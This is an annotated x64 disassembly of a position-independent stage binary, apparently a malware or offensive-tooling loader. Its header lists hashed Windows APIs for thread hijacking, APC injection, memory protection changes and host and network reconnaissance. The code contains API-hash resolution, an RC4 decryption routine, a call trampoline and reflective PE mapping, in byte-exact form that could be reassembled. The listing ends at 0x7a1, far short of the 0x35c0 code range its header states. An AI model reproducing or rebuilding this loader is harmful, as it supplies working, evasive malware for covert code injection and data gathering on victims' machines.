; reference disassembly of 34_stage_core_wait_x64.bin (x64, 13792 bytes)
;==============================================================================
; entry point: 0x00000000
; API resolver: 0xf50; module lookup: 0x1110; name hash: 0x18a0
; wait logic: hash load 0x2265, call 0x24d3: WaitForSingleObject((HANDLE)-1, INFINITE) [rcx=-1, edx=-1] (blocking wait variant)
; code range: 0x0000..0x35c0; trailing data: 0x35c0..0x35e0 (32 bytes)
; sha256: 5ac40a635a255faafbe8dbca9f4a6d32f449d7c0faf132d5b714f215cb3d52f2
; API hashes observed in this module:
;   0x7d7f8ad8  RtlInitializeResource
;   0xd91c3f58  NtCreateThreadEx
;   0x5b702c37  NtAlertResumeThread
;   0xede63211  QueueUserAPC
;   0xc80d1dce  NtQueueApcThread
;   0x5056e39f  NtGetContextThread
;   0xd3f495eb  NtSetContextThread
;   0x5bf85008  GetThreadContext
;   0x628ee626  SetThreadContext
;   0x26d8a9e4  GetSystemTimeAsFileTime
;   0x2be62485  LoadLibraryExA
;   0x5775ba57  RtlLookupFunctionEntry
;   0xd811ed97  RtlAllocateHeap
;   0x97ad5c6a  BaseThreadInitThunk
;   0xbc61eedd  NtQueryInformationThread
;   0x4403dbad  RtlUserThreadStart
;   0xce1f3910  NtProtectVirtualMemory
;   0x6e2a0952  NtFlushInstructionCache
;   0x7cd38ecb  RtlFreeHeap
;   0x451b6c4c  LdrGetDllHandleEx
;   0x12e6f825  LdrGetProcedureAddress
;   0x45fdbaf4  RtlExitUserThread
;   0xfe6e3d5a  [module] kernel32.dll
;   0xcff37e2f  [module] kernelbase.dll
;   0x7bd7a4ab  WaitForSingleObject
;   0x0007c671  CreateThread
;   0xc5185ab8  unresolved API hash (used with export resolver)
;   0x1eb88720  GetEnvironmentStringsA
;   0x218882e6  FreeEnvironmentStringsA
;   0xe1d4e82b  GetComputerNameExA
;   0x81b69007  GetUserNameA
;   0xf9ca48e2  DnsQuery_A
;   0x1d49c73a  DnsFree
;   0x5470cdbf  WSAStartup
;   0x2d595d7c  WSACleanup
;   0x33aefb42  gethostbyname
;   0xc8fb9a2c  inet_ntoa
;   0xdf411511  NtAllocateVirtualMemory
;==============================================================================
; --- entry point (position independent) ---
00000000: 51                         push rcx
00000001: 52                         push rdx
00000002: 41 50                      push r8
00000004: 41 51                      push r9
00000006: 4c 89 c1                   mov rcx, r8
00000009: 4c 89 ca                   mov rdx, r9
0000000c: 48 83 ec 10                sub rsp, 0x10
00000010: e8 eb 18 00 00             call 0x1900
00000015: 48 83 c4 10                add rsp, 0x10
00000019: 41 59                      pop r9
0000001b: 41 58                      pop r8
0000001d: 5a                         pop rdx
0000001e: 59                         pop rcx
0000001f: 50                         push rax
00000020: 41 51                      push r9
00000022: 48 83 ec 10                sub rsp, 0x10
00000026: e8 d5 18 00 00             call 0x1900
0000002b: 48 83 c4 10                add rsp, 0x10
0000002f: 48 89 c1                   mov rcx, rax
00000032: 41 59                      pop r9
00000034: 41 58                      pop r8
00000036: 48 83 ec 20                sub rsp, 0x20
0000003a: e8 b1 1f 00 00             call 0x1ff0
0000003f: eb 33                      jmp 0x74
00000041: eb 1b                      jmp 0x5e
00000043: eb 23                      jmp 0x68
00000045: eb 2d                      jmp 0x74
00000047: eb 37                      jmp 0x80
00000049: eb 41                      jmp 0x8c
0000004b: eb 1b                      jmp 0x68
0000004d: eb 06                      jmp 0x55
0000004f: eb 04                      jmp 0x55
00000051: eb 02                      jmp 0x55
00000053: eb 13                      jmp 0x68
00000055: 49 89 ca                   mov r10, rcx
00000058: 4c 89 c0                   mov rax, r8
0000005b: 41 ff e1                   jmp r9
0000005e: 49 89 ca                   mov r10, rcx
00000061: 4c 89 c8                   mov rax, r9
00000064: ff 64 24 28                jmp qword ptr [rsp + 0x28]
00000068: 49 89 ca                   mov r10, rcx
0000006b: 48 8b 44 24 30             mov rax, qword ptr [rsp + 0x30]
00000070: ff 64 24 38                jmp qword ptr [rsp + 0x38]
00000074: 49 89 ca                   mov r10, rcx
00000077: 48 8b 44 24 38             mov rax, qword ptr [rsp + 0x38]
0000007c: ff 64 24 40                jmp qword ptr [rsp + 0x40]
00000080: 49 89 ca                   mov r10, rcx
00000083: 48 8b 44 24 50             mov rax, qword ptr [rsp + 0x50]
00000088: ff 64 24 58                jmp qword ptr [rsp + 0x58]
0000008c: 49 89 ca                   mov r10, rcx
0000008f: 48 8b 44 24 60             mov rax, qword ptr [rsp + 0x60]
00000094: ff 64 24 68                jmp qword ptr [rsp + 0x68]
00000098: 48 8b 04 24                mov rax, qword ptr [rsp]
0000009c: c3                         ret
0000009d: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000000a0: 48 2b 62 20                sub rsp, qword ptr [rdx + 0x20]
000000a4: 49 89 e0                   mov r8, rsp
000000a7: 4c 8b 4a 18                mov r9, qword ptr [rdx + 0x18]
000000ab: 4c 8b 52 20                mov r10, qword ptr [rdx + 0x20]
000000af: 4d 31 db                   xor r11, r11
000000b2: e9 07 01 00 00             jmp 0x1be
000000b7: 4c 8b 11                   mov r10, qword ptr [rcx]
000000ba: 48 8b 41 08                mov rax, qword ptr [rcx + 8]
000000be: 48 c1 e0 03                shl rax, 3
000000c2: e9 0d 01 00 00             jmp 0x1d4
000000c7: 49 8b 45 10                mov rax, qword ptr [r13 + 0x10]
000000cb: 48 85 c0                   test rax, rax
000000ce: 74 18                      je 0xe8
000000d0: 48 83 f8 04                cmp rax, 4
000000d4: 74 5a                      je 0x130
000000d6: 48 83 f8 01                cmp rax, 1
000000da: 74 1e                      je 0xfa
000000dc: 48 83 f8 03                cmp rax, 3
000000e0: 74 3c                      je 0x11e
000000e2: 48 83 f8 02                cmp rax, 2
000000e6: 74 24                      je 0x10c
000000e8: 49 89 5d 10                mov qword ptr [r13 + 0x10], rbx
000000ec: 48 8d 1d 00 00 00 00       lea rbx, [rip]
000000f3: 48 83 eb b1                sub rbx, -0x4f
000000f7: 41 ff e2                   jmp r10
000000fa: 49 89 6d 10                mov qword ptr [r13 + 0x10], rbp
000000fe: 48 8d 2d 00 00 00 00       lea rbp, [rip]
00000105: 48 83 ed c3                sub rbp, -0x3d
00000109: 41 ff e2                   jmp r10
0000010c: 49 89 7d 10                mov qword ptr [r13 + 0x10], rdi
00000110: 48 8d 3d 00 00 00 00       lea rdi, [rip]
00000117: 48 83 ef d5                sub rdi, -0x2b
0000011b: 41 ff e2                   jmp r10
0000011e: 49 89 75 10                mov qword ptr [r13 + 0x10], rsi
00000122: 48 8d 35 00 00 00 00       lea rsi, [rip]
00000129: 48 83 ee e7                sub rsi, -0x19
0000012d: 41 ff e2                   jmp r10
00000130: 4d 89 65 10                mov qword ptr [r13 + 0x10], r12
00000134: 4c 8d 25 00 00 00 00       lea r12, [rip]
0000013b: 49 83 ec f9                sub r12, -7
0000013f: 41 ff e2                   jmp r10
00000142: 49 8b 4d 08                mov rcx, qword ptr [r13 + 8]
00000146: 48 85 c9                   test rcx, rcx
00000149: 74 1f                      je 0x16a
0000014b: 48 83 f9 02                cmp rcx, 2
0000014f: 74 25                      je 0x176
00000151: 48 83 f9 04                cmp rcx, 4
00000155: 74 2b                      je 0x182
00000157: 48 83 f9 01                cmp rcx, 1
0000015b: 74 13                      je 0x170
0000015d: 48 83 f9 03                cmp rcx, 3
00000161: 74 19                      je 0x17c
00000163: 49 8b 65 00                mov rsp, qword ptr [r13]
00000167: 41 5d                      pop r13
00000169: c3                         ret
0000016a: 49 8b 5d 10                mov rbx, qword ptr [r13 + 0x10]
0000016e: eb f3                      jmp 0x163
00000170: 49 8b 6d 10                mov rbp, qword ptr [r13 + 0x10]
00000174: eb ed                      jmp 0x163
00000176: 49 8b 7d 10                mov rdi, qword ptr [r13 + 0x10]
0000017a: eb e7                      jmp 0x163
0000017c: 49 8b 75 10                mov rsi, qword ptr [r13 + 0x10]
00000180: eb e1                      jmp 0x163
00000182: 4d 8b 65 10                mov r12, qword ptr [r13 + 0x10]
00000186: eb db                      jmp 0x163
00000188: 41 55                      push r13
0000018a: 49 89 d5                   mov r13, rdx
0000018d: 48 89 22                   mov qword ptr [rdx], rsp
00000190: 48 81 ec 00 04 00 00       sub rsp, 0x400
00000197: 48 31 c0                   xor rax, rax
0000019a: 50                         push rax
0000019b: 48 8b 42 20                mov rax, qword ptr [rdx + 0x20]
0000019f: 48 83 c0 10                add rax, 0x10
000001a3: 48 83 e0 0f                and rax, 0xf
000001a7: 48 85 c0                   test rax, rax
000001aa: 0f 84 f0 fe ff ff          je 0xa0
000001b0: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
000001b4: 58                         pop rax
000001b5: 48 31 c0                   xor rax, rax
000001b8: 50                         push rax
000001b9: e9 e2 fe ff ff             jmp 0xa0
000001be: 4d 39 d3                   cmp r11, r10
000001c1: 0f 8d f0 fe ff ff          jge 0xb7
000001c7: 43 8a 04 19                mov al, byte ptr [r9 + r11]
000001cb: 43 88 04 18                mov byte ptr [r8 + r11], al
000001cf: 49 ff c3                   inc r11
000001d2: eb ea                      jmp 0x1be
000001d4: 4c 8b 44 01 08             mov r8, qword ptr [rcx + rax + 8]
000001d9: 4c 89 04 04                mov qword ptr [rsp + rax], r8
000001dd: 48 83 e8 08                sub rax, 8
000001e1: 75 f1                      jne 0x1d4
000001e3: 48 8b 51 18                mov rdx, qword ptr [rcx + 0x18]
000001e7: 4c 8b 41 20                mov r8, qword ptr [rcx + 0x20]
000001eb: 4c 8b 49 28                mov r9, qword ptr [rcx + 0x28]
000001ef: 48 8b 49 10                mov rcx, qword ptr [rcx + 0x10]
000001f3: e9 cf fe ff ff             jmp 0xc7
000001f8: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000200: 55                         push rbp
00000201: 31 c0                      xor eax, eax
00000203: 48 89 e5                   mov rbp, rsp
00000206: 41 55                      push r13
00000208: 49 89 d5                   mov r13, rdx
0000020b: 41 54                      push r12
0000020d: 57                         push rdi
0000020e: 4c 89 cf                   mov rdi, r9
00000211: 56                         push rsi
00000212: 44 89 c6                   mov esi, r8d
00000215: 53                         push rbx
00000216: 48 89 cb                   mov rbx, rcx
00000219: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
0000021d: 48 81 ec 20 01 00 00       sub rsp, 0x120
00000224: 44 8b 4d 30                mov r9d, dword ptr [rbp + 0x30]
00000228: 4c 8d 64 24 20             lea r12, [rsp + 0x20]
0000022d: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000230: 41 88 04 04                mov byte ptr [r12 + rax], al
00000234: 48 83 c0 01                add rax, 1
00000238: 48 3d 00 01 00 00          cmp rax, 0x100
0000023e: 75 f0                      jne 0x230
00000240: 4d 89 e3                   mov r11, r12
00000243: 45 31 c0                   xor r8d, r8d
00000246: 45 31 d2                   xor r10d, r10d
00000249: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000250: 44 89 d0                   mov eax, r10d
00000253: 41 0f b6 0b                movzx ecx, byte ptr [r11]
00000257: 41 83 c2 01                add r10d, 1
0000025b: 49 83 c3 01                add r11, 1
0000025f: 99                         cdq
00000260: 41 f7 f9                   idiv r9d
00000263: 48 63 d2                   movsxd rdx, edx
00000266: 0f b6 04 17                movzx eax, byte ptr [rdi + rdx]
0000026a: 01 c8                      add eax, ecx
0000026c: 44 01 c0                   add eax, r8d
0000026f: 44 0f b6 c0                movzx r8d, al
00000273: 0f b6 c0                   movzx eax, al
00000276: 4c 01 e0                   add rax, r12
00000279: 0f b6 10                   movzx edx, byte ptr [rax]
0000027c: 41 88 53 ff                mov byte ptr [r11 - 1], dl
00000280: 88 08                      mov byte ptr [rax], cl
00000282: 41 81 fa 00 01 00 00       cmp r10d, 0x100
00000289: 75 c5                      jne 0x250
0000028b: 41 89 f1                   mov r9d, esi
0000028e: 49 89 d8                   mov r8, rbx
00000291: 4c 89 ea                   mov rdx, r13
00000294: 4c 89 e1                   mov rcx, r12
00000297: e8 14 00 00 00             call 0x2b0
0000029c: 48 8d 65 d8                lea rsp, [rbp - 0x28]
000002a0: 5b                         pop rbx
000002a1: 5e                         pop rsi
000002a2: 5f                         pop rdi
000002a3: 41 5c                      pop r12
000002a5: 41 5d                      pop r13
000002a7: 5d                         pop rbp
000002a8: c3                         ret
000002a9: 90                         nop
000002aa: 90                         nop
000002ab: 90                         nop
000002ac: 90                         nop
000002ad: 90                         nop
000002ae: 90                         nop
000002af: 90                         nop
000002b0: 45 85 c9                   test r9d, r9d
000002b3: 74 6b                      je 0x320
000002b5: 41 56                      push r14
000002b7: 45 31 db                   xor r11d, r11d
000002ba: 57                         push rdi
000002bb: 41 8d 79 ff                lea edi, [r9 - 1]
000002bf: 56                         push rsi
000002c0: 31 f6                      xor esi, esi
000002c2: 53                         push rbx
000002c3: 31 db                      xor ebx, ebx
000002c5: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000002c8: 8d 46 01                   lea eax, [rsi + 1]
000002cb: 0f b6 f0                   movzx esi, al
000002ce: 0f b6 c0                   movzx eax, al
000002d1: 48 01 c8                   add rax, rcx
000002d4: 44 0f b6 08                movzx r9d, byte ptr [rax]
000002d8: 45 8d 14 19                lea r10d, [r9 + rbx]
000002dc: 41 0f b6 da                movzx ebx, r10b
000002e0: 45 0f b6 d2                movzx r10d, r10b
000002e4: 49 01 ca                   add r10, rcx
000002e7: 45 0f b6 32                movzx r14d, byte ptr [r10]
000002eb: 44 88 30                   mov byte ptr [rax], r14b
000002ee: 45 88 0a                   mov byte ptr [r10], r9b
000002f1: 44 02 08                   add r9b, byte ptr [rax]
000002f4: 45 0f b6 c9                movzx r9d, r9b
000002f8: 42 0f b6 04 09             movzx eax, byte ptr [rcx + r9]
000002fd: 43 32 04 18                xor al, byte ptr [r8 + r11]
00000301: 42 88 04 1a                mov byte ptr [rdx + r11], al
00000305: 4c 89 d8                   mov rax, r11
00000308: 49 83 c3 01                add r11, 1
0000030c: 48 39 f8                   cmp rax, rdi
0000030f: 75 b7                      jne 0x2c8
00000311: 5b                         pop rbx
00000312: 5e                         pop rsi
00000313: 5f                         pop rdi
00000314: 41 5e                      pop r14
00000316: c3                         ret
00000317: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000320: c3                         ret
00000321: 90                         nop
00000322: 90                         nop
00000323: 90                         nop
00000324: 90                         nop
00000325: 90                         nop
00000326: 90                         nop
00000327: 90                         nop
00000328: 90                         nop
00000329: 90                         nop
0000032a: 90                         nop
0000032b: 90                         nop
0000032c: 90                         nop
0000032d: 90                         nop
0000032e: 90                         nop
0000032f: 90                         nop
00000330: 53                         push rbx
00000331: 45 31 c9                   xor r9d, r9d
00000334: 48 89 d3                   mov rbx, rdx
00000337: 45 31 db                   xor r11d, r11d
0000033a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000340: 44 89 c8                   mov eax, r9d
00000343: 46 0f b6 14 09             movzx r10d, byte ptr [rcx + r9]
00000348: 99                         cdq
00000349: 41 f7 f8                   idiv r8d
0000034c: 48 63 d2                   movsxd rdx, edx
0000034f: 0f b6 04 13                movzx eax, byte ptr [rbx + rdx]
00000353: 44 01 d0                   add eax, r10d
00000356: 44 01 d8                   add eax, r11d
00000359: 44 0f b6 d8                movzx r11d, al
0000035d: 0f b6 c0                   movzx eax, al
00000360: 48 01 c8                   add rax, rcx
00000363: 0f b6 10                   movzx edx, byte ptr [rax]
00000366: 42 88 14 09                mov byte ptr [rcx + r9], dl
0000036a: 49 83 c1 01                add r9, 1
0000036e: 44 88 10                   mov byte ptr [rax], r10b
00000371: 49 81 f9 00 01 00 00       cmp r9, 0x100
00000378: 75 c6                      jne 0x340
0000037a: 5b                         pop rbx
0000037b: c3                         ret
0000037c: 90                         nop
0000037d: 90                         nop
0000037e: 90                         nop
0000037f: 90                         nop
00000380: 55                         push rbp
00000381: 48 89 e5                   mov rbp, rsp
00000384: 41 57                      push r15
00000386: 41 56                      push r14
00000388: 41 55                      push r13
0000038a: 41 54                      push r12
0000038c: 49 89 cc                   mov r12, rcx
0000038f: 57                         push rdi
00000390: 56                         push rsi
00000391: 48 89 d6                   mov rsi, rdx
00000394: ba 40 01 00 00             mov edx, 0x140
00000399: 53                         push rbx
0000039a: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
0000039e: 48 81 ec 10 01 00 00       sub rsp, 0x110
000003a5: 48 8b 99 f0 02 00 00       mov rbx, qword ptr [rcx + 0x2f0]
000003ac: 31 c9                      xor ecx, ecx
000003ae: 48 c7 44 24 78 00 00 00 00 mov qword ptr [rsp + 0x78], 0
000003b7: 48 c7 84 24 80 00 00 00 00 00 00 00 mov qword ptr [rsp + 0x80], 0
000003c3: 48 63 7b 3c                movsxd rdi, dword ptr [rbx + 0x3c]
000003c7: 48 c7 84 24 88 00 00 00 00 00 00 00 mov qword ptr [rsp + 0x88], 0
000003d3: 48 01 df                   add rdi, rbx
000003d6: 8b 47 50                   mov eax, dword ptr [rdi + 0x50]
000003d9: 48 89 84 24 90 00 00 00    mov qword ptr [rsp + 0x90], rax
000003e1: e8 1a 15 00 00             call 0x1900
000003e6: 48 8d 4c 24 78             lea rcx, [rsp + 0x78]
000003eb: 4c 8d 8c 24 90 00 00 00    lea r9, [rsp + 0x90]
000003f3: 49 89 c5                   mov r13, rax
000003f6: 49 8b 84 24 d8 02 00 00    mov rax, qword ptr [r12 + 0x2d8]
000003fe: 4c 8d 84 24 88 00 00 00    lea r8, [rsp + 0x88]
00000406: 49 89 45 18                mov qword ptr [r13 + 0x18], rax
0000040a: 49 8b 04 24                mov rax, qword ptr [r12]
0000040e: 49 89 85 28 01 00 00       mov qword ptr [r13 + 0x128], rax
00000415: 49 8b 44 24 08             mov rax, qword ptr [r12 + 8]
0000041a: 49 89 85 30 01 00 00       mov qword ptr [r13 + 0x130], rax
00000421: 49 8b 44 24 10             mov rax, qword ptr [r12 + 0x10]
00000426: 49 89 85 38 01 00 00       mov qword ptr [r13 + 0x138], rax
0000042d: 48 8d 84 24 80 00 00 00    lea rax, [rsp + 0x80]
00000435: 4c 89 6c 24 28             mov qword ptr [rsp + 0x28], r13
0000043a: 48 89 c2                   mov rdx, rax
0000043d: 4c 89 64 24 20             mov qword ptr [rsp + 0x20], r12
00000442: 48 89 44 24 68             mov qword ptr [rsp + 0x68], rax
00000447: e8 24 25 00 00             call 0x2970
0000044c: 48 8b 8c 24 80 00 00 00    mov rcx, qword ptr [rsp + 0x80]
00000454: 44 8b 47 54                mov r8d, dword ptr [rdi + 0x54]
00000458: 48 89 da                   mov rdx, rbx
0000045b: e8 e0 26 00 00             call 0x2b40
00000460: 0f b7 47 14                movzx eax, word ptr [rdi + 0x14]
00000464: 0f b7 4f 06                movzx ecx, word ptr [rdi + 6]
00000468: 48 8d 44 07 18             lea rax, [rdi + rax + 0x18]
0000046d: 85 c9                      test ecx, ecx
0000046f: 74 3d                      je 0x4ae
00000471: 8d 51 ff                   lea edx, [rcx - 1]
00000474: 4c 8d 78 28                lea r15, [rax + 0x28]
00000478: 48 8d 14 92                lea rdx, [rdx + rdx*4]
0000047c: 4d 8d 34 d7                lea r14, [r15 + rdx*8]
00000480: eb 0a                      jmp 0x48c
00000482: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000488: 49 83 c7 28                add r15, 0x28
0000048c: 8b 50 14                   mov edx, dword ptr [rax + 0x14]
0000048f: 44 8b 40 10                mov r8d, dword ptr [rax + 0x10]
00000493: 8b 48 0c                   mov ecx, dword ptr [rax + 0xc]
00000496: 48 03 8c 24 80 00 00 00    add rcx, qword ptr [rsp + 0x80]
0000049e: 48 01 da                   add rdx, rbx
000004a1: e8 9a 26 00 00             call 0x2b40
000004a6: 4c 89 f8                   mov rax, r15
000004a9: 4d 39 f7                   cmp r15, r14
000004ac: 75 da                      jne 0x488
000004ae: 48 8b 54 24 68             mov rdx, qword ptr [rsp + 0x68]
000004b3: 48 89 f9                   mov rcx, rdi
000004b6: e8 a5 12 00 00             call 0x1760
000004bb: 48 8b 94 24 80 00 00 00    mov rdx, qword ptr [rsp + 0x80]
000004c3: 44 8b 77 28                mov r14d, dword ptr [rdi + 0x28]
000004c7: 49 8b 8c 24 00 03 00 00    mov rcx, qword ptr [r12 + 0x300]
000004cf: 49 8d 04 16                lea rax, [r14 + rdx]
000004d3: 48 89 44 24 60             mov qword ptr [rsp + 0x60], rax
000004d8: 48 63 42 3c                movsxd rax, dword ptr [rdx + 0x3c]
000004dc: 48 01 d0                   add rax, rdx
000004df: 0f b7 50 14                movzx edx, word ptr [rax + 0x14]
000004e3: 0f b7 58 06                movzx ebx, word ptr [rax + 6]
000004e7: 4c 8d 54 10 18             lea r10, [rax + rdx + 0x18]
000004ec: 49 8b 84 24 e0 02 00 00    mov rax, qword ptr [r12 + 0x2e0]
000004f4: ba 08 00 00 00             mov edx, 8
000004f9: 4c 89 54 24 68             mov qword ptr [rsp + 0x68], r10
000004fe: 49 89 45 00                mov qword ptr [r13], rax
00000502: 49 8b 84 24 e8 02 00 00    mov rax, qword ptr [r12 + 0x2e8]
0000050a: 49 89 45 08                mov qword ptr [r13 + 8], rax
0000050e: e8 ed 13 00 00             call 0x1900
00000513: 41 8b 94 24 18 02 00 00    mov edx, dword ptr [r12 + 0x218]
0000051b: 4c 8b 54 24 68             mov r10, qword ptr [rsp + 0x68]
00000520: 49 89 45 10                mov qword ptr [r13 + 0x10], rax
00000524: 49 8b 84 24 10 02 00 00    mov rax, qword ptr [r12 + 0x210]
0000052c: 8d 4a ff                   lea ecx, [rdx - 1]
0000052f: 41 89 95 80 00 00 00       mov dword ptr [r13 + 0x80], edx
00000536: 49 89 45 78                mov qword ptr [r13 + 0x78], rax
0000053a: 31 c0                      xor eax, eax
0000053c: 85 d2                      test edx, edx
0000053e: 7e 1c                      jle 0x55c
00000540: 49 8b 94 c4 20 02 00 00    mov rdx, qword ptr [r12 + rax*8 + 0x220]
00000548: 49 89 94 c5 88 00 00 00    mov qword ptr [r13 + rax*8 + 0x88], rdx
00000550: 48 89 c2                   mov rdx, rax
00000553: 48 83 c0 01                add rax, 1
00000557: 48 39 d1                   cmp rcx, rdx
0000055a: 75 e4                      jne 0x540
0000055c: 48 8b 84 24 90 00 00 00    mov rax, qword ptr [rsp + 0x90]
00000564: 48 8b 94 24 80 00 00 00    mov rdx, qword ptr [rsp + 0x80]
0000056c: 4d 89 55 30                mov qword ptr [r13 + 0x30], r10
00000570: 41 89 5d 38                mov dword ptr [r13 + 0x38], ebx
00000574: 49 89 45 28                mov qword ptr [r13 + 0x28], rax
00000578: 65 48 8b 04 25 60 00 00 00 mov rax, qword ptr gs:[0x60]
00000581: 48 8b 80 bc 00 00 00       mov rax, qword ptr [rax + 0xbc]
00000588: 49 89 55 20                mov qword ptr [r13 + 0x20], rdx
0000058c: 83 e0 70                   and eax, 0x70
0000058f: 3c 70                      cmp al, 0x70
00000591: 0f 84 ca 03 00 00          je 0x961
00000597: 8d 43 ff                   lea eax, [rbx - 1]
0000059a: 85 db                      test ebx, ebx
0000059c: 0f 84 be 00 00 00          je 0x660
000005a2: 49 8d 5a 28                lea rbx, [r10 + 0x28]
000005a6: 48 8d 04 80                lea rax, [rax + rax*4]
000005aa: 48 8d 04 c3                lea rax, [rbx + rax*8]
000005ae: 4c 8d bc 24 a0 00 00 00    lea r15, [rsp + 0xa0]
000005b6: 48 89 44 24 68             mov qword ptr [rsp + 0x68], rax
000005bb: 4c 8d b4 24 98 00 00 00    lea r14, [rsp + 0x98]
000005c3: 48 8d 7c 24 74             lea rdi, [rsp + 0x74]
000005c8: eb 3e                      jmp 0x608
000005ca: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000005d0: 8b 44 24 74                mov eax, dword ptr [rsp + 0x74]
000005d4: 48 89 7c 24 28             mov qword ptr [rsp + 0x28], rdi
000005d9: 4d 89 f9                   mov r9, r15
000005dc: 4d 89 f0                   mov r8, r14
000005df: 4c 89 e1                   mov rcx, r12
000005e2: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
000005e6: 48 c7 c2 ff ff ff ff       mov rdx, 0xffffffffffffffff
000005ed: e8 de 2c 00 00             call 0x32d0
000005f2: 49 89 da                   mov r10, rbx
000005f5: 48 3b 5c 24 68             cmp rbx, qword ptr [rsp + 0x68]
000005fa: 74 64                      je 0x660
000005fc: 48 8b 94 24 80 00 00 00    mov rdx, qword ptr [rsp + 0x80]
00000604: 48 83 c3 28                add rbx, 0x28
00000608: 41 8b 42 0c                mov eax, dword ptr [r10 + 0xc]
0000060c: c7 44 24 74 00 00 00 00    mov dword ptr [rsp + 0x74], 0
00000614: 48 01 d0                   add rax, rdx
00000617: 48 89 84 24 98 00 00 00    mov qword ptr [rsp + 0x98], rax
0000061f: 41 8b 42 08                mov eax, dword ptr [r10 + 8]
00000623: 48 89 84 24 a0 00 00 00    mov qword ptr [rsp + 0xa0], rax
0000062b: 41 8b 42 24                mov eax, dword ptr [r10 + 0x24]
0000062f: a9 00 00 00 40             test eax, 0x40000000
00000634: 74 0b                      je 0x641
00000636: 99                         cdq
00000637: 83 e2 02                   and edx, 2
0000063a: 83 c2 02                   add edx, 2
0000063d: 89 54 24 74                mov dword ptr [rsp + 0x74], edx
00000641: 25 00 00 00 60             and eax, 0x60000000
00000646: 3d 00 00 00 60             cmp eax, 0x60000000
0000064b: 75 83                      jne 0x5d0
0000064d: c7 44 24 74 20 00 00 00    mov dword ptr [rsp + 0x74], 0x20
00000655: b8 20 00 00 00             mov eax, 0x20
0000065a: e9 75 ff ff ff             jmp 0x5d4
0000065f: 90                         nop
00000660: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00000669: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
0000066d: 4d 8b 84 24 f0 02 00 00    mov r8, qword ptr [r12 + 0x2f0]
00000675: 31 d2                      xor edx, edx
00000677: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
0000067b: 41 ff 94 24 c8 00 00 00    call qword ptr [r12 + 0xc8]
00000683: 45 0f b7 8c 24 80 01 00 00 movzx r9d, word ptr [r12 + 0x180]
0000068c: 66 45 85 c9                test r9w, r9w
00000690: 0f 85 f2 02 00 00          jne 0x988
00000696: 45 31 c0                   xor r8d, r8d
00000699: 31 d2                      xor edx, edx
0000069b: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
000006a2: 41 ff 94 24 78 01 00 00    call qword ptr [r12 + 0x178]
000006aa: 49 8b 45 48                mov rax, qword ptr [r13 + 0x48]
000006ae: 48 85 c0                   test rax, rax
000006b1: 0f 84 28 01 00 00          je 0x7df
000006b7: 49 83 bc 24 b8 00 00 00 00 cmp qword ptr [r12 + 0xb8], 0
000006c0: 0f 84 19 01 00 00          je 0x7df
000006c6: 4d 8b 7d 60                mov r15, qword ptr [r13 + 0x60]
000006ca: 48 63 50 3c                movsxd rdx, dword ptr [rax + 0x3c]
000006ce: 31 c9                      xor ecx, ecx
000006d0: 49 c1 ef 04                shr r15, 4
000006d4: 8b 5c 10 50                mov ebx, dword ptr [rax + rdx + 0x50]
000006d8: 44 89 fa                   mov edx, r15d
000006db: c1 e2 04                   shl edx, 4
000006de: 81 c3 ff 0f 00 00          add ebx, 0xfff
000006e4: e8 17 12 00 00             call 0x1900
000006e9: 81 e3 00 f0 ff ff          and ebx, 0xfffff000
000006ef: 48 89 c7                   mov rdi, rax
000006f2: 4d 85 ff                   test r15, r15
000006f5: 74 32                      je 0x729
000006f7: 49 8b 4d 68                mov rcx, qword ptr [r13 + 0x68]
000006fb: 4d 89 f8                   mov r8, r15
000006fe: 49 c1 e0 04                shl r8, 4
00000702: 49 01 c0                   add r8, rax
00000705: 48 29 c1                   sub rcx, rax
00000708: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000710: 48 8d 14 01                lea rdx, [rcx + rax]
00000714: 48 c7 40 08 01 00 00 00    mov qword ptr [rax + 8], 1
0000071c: 48 83 c0 10                add rax, 0x10
00000720: 48 89 50 f0                mov qword ptr [rax - 0x10], rdx
00000724: 4c 39 c0                   cmp rax, r8
00000727: 75 e7                      jne 0x710
00000729: 49 8b 84 24 b8 00 00 00    mov rax, qword ptr [r12 + 0xb8]
00000731: 48 8d 94 24 a0 00 00 00    lea rdx, [rsp + 0xa0]
00000739: 4c 8d 84 24 98 00 00 00    lea r8, [rsp + 0x98]
00000741: 4c 89 e1                   mov rcx, r12
00000744: c7 84 24 98 00 00 00 00 00 00 00 mov dword ptr [rsp + 0x98], 0
0000074f: 48 89 84 24 a0 00 00 00    mov qword ptr [rsp + 0xa0], rax
00000757: 49 8b 45 48                mov rax, qword ptr [r13 + 0x48]
0000075b: 48 c7 84 24 a8 00 00 00 05 00 00 00 mov qword ptr [rsp + 0xa8], 5
00000767: 48 c7 84 24 b0 00 00 00 ff ff ff ff mov qword ptr [rsp + 0xb0], 0xffffffffffffffff
00000773: 48 89 84 24 b8 00 00 00    mov qword ptr [rsp + 0xb8], rax
0000077b: 48 89 9c 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], rbx
00000783: 4c 89 bc 24 c8 00 00 00    mov qword ptr [rsp + 0xc8], r15
0000078b: 48 89 bc 24 d0 00 00 00    mov qword ptr [rsp + 0xd0], rdi
00000793: e8 d8 12 00 00             call 0x1a70
00000798: 8b 84 24 98 00 00 00       mov eax, dword ptr [rsp + 0x98]
0000079f: 85 c0                      test eax, eax
000007a1: 75 1e                      jne 0x7c1
